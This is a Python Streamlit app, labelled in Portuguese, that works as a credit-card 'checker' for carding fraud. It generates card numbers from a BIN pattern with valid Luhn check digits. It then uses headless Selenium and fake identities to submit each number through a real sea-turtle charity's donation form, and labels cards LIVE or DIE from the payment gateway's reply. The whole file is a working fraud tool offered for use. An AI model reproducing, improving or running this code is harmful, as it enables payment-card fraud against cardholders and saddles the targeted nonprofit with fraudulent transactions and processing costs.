import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

# Configuração
st.set_page_config(page_title="Checker REAL - SeaTurtle", page_icon="🐢", layout="wide")
fake = Faker('en_US')

st.title("🐢 Checker Real - SeaTurtle (Precisão)")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_no_seaturtle(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        driver.get("https://www.seaturtle.org/payform.shtml")
        time.sleep(4)
        
        # ETAPA 1: DADOS PESSOAIS
        driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
        driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
        driver.find_element(By.NAME, "x_email").send_keys(fake.email())
        radio_buttons = driver.find_elements(By.XPATH, "//input[@type='radio']")
        if radio_buttons:
            driver.execute_script("arguments[0].click();", radio_buttons[0])
        driver.execute_script("document.forms[0].submit();")

        # ETAPA 2: CONFIRMAÇÃO DE VALOR
        time.sleep(4)
        driver.execute_script("document.forms[0].submit();")

        # ETAPA 3: PAGAMENTO COM CARTÃO
        time.sleep(5) 
        driver.find_element(By.NAME, "x_card_num").send_keys(cc)
        driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
        driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
        driver.execute_script("document.forms[0].submit();")

        # RESULTADO: ESPERA AUMENTADA PARA 20 SEGUNDOS (TEMPO DO BANCO)
        time.sleep(20) 
        resultado = driver.page_source.lower()
        
        # Captura mensagens comuns do Authorize.net
        if "approved" in resultado or "thank you" in resultado:
            return "LIVE", "Aprovado com Sucesso!", None
        elif "declined" in resultado:
            return "DIE", "Cartão Recusado (Declined)", None
        elif "insufficient funds" in resultado:
            return "LIVE", "Cartão Válido (Saldo Insuficiente)", None
        elif "error" in resultado:
            # Tenta pegar o texto do erro na tela para sabermos o motivo
            try:
                # O Authorize.net costuma mostrar erros em fontes vermelhas ou negrito
                erro_txt = driver.find_element(By.XPATH, "//font[@color='red'] | //b").text
                return "DIE", f"Banco disse: {erro_txt}", None
            except:
                return "DIE", "Erro de transação (Verifique validade/CVV)", None
        else:
            return "DIE", "Resposta desconhecida do banco", driver.get_screenshot_as_base64()

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 INICIAR TESTE REAL"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Aguardando resposta final do banco (pode levar 30s)..."):
            status, msg, print_tela = checar_no_seaturtle(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Diagnóstico da Resposta do Banco")
